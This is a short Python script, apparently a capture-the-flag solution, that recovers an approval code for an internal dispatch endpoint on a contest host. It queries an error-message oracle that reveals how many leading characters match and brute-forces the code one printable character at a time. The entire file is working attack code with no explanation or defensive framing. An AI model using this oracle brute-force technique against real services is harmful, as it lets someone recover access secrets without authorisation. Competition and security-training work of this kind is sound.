"""internal_dispatch の承認コードは、先頭一致文字数をエラーメッセージで返すオラクル。
1文字ずつ総当たりして復元する(各桁は印字可能ASCII程度を仮定)。"""
import re
import requests

B = "http://web-04.ctfd.contest"
DISPATCH = B + "/internal/dispatch-6504f666"

CHARSET = [chr(c) for c in range(0x21, 0x7f)]  # 印字可能ASCII


def match_len(code):
    r = requests.post(DISPATCH, data={"approval_code": code, "to": "audit", "level": "極秘"}, timeout=10)
    if r.status_code == 200:
        return None, r.text  # 承認成功
    m = re.search(r"先頭 (\d+) 文字まで一致", r.text)
    return (int(m.group(1)) if m else -1), r.text


def recover(max_len=64):
    known = ""
    for pos in range(max_len):
        found = None
        for ch in CHARSET:
            cand = known + ch
            k, _ = match_len(cand)
            if k is None:
                return cand, True
            if k >= pos + 1:
                found = ch
                break
        if found is None:
            break
        known += found
        print("progress:", known)
    return known, False


if __name__ == "__main__":
    code, success = recover()
    print("approval_code =", code, "success=", success)
    if not success:
        k, body = match_len(code)
        print("final check:", k, body)
    else:
        print(code)
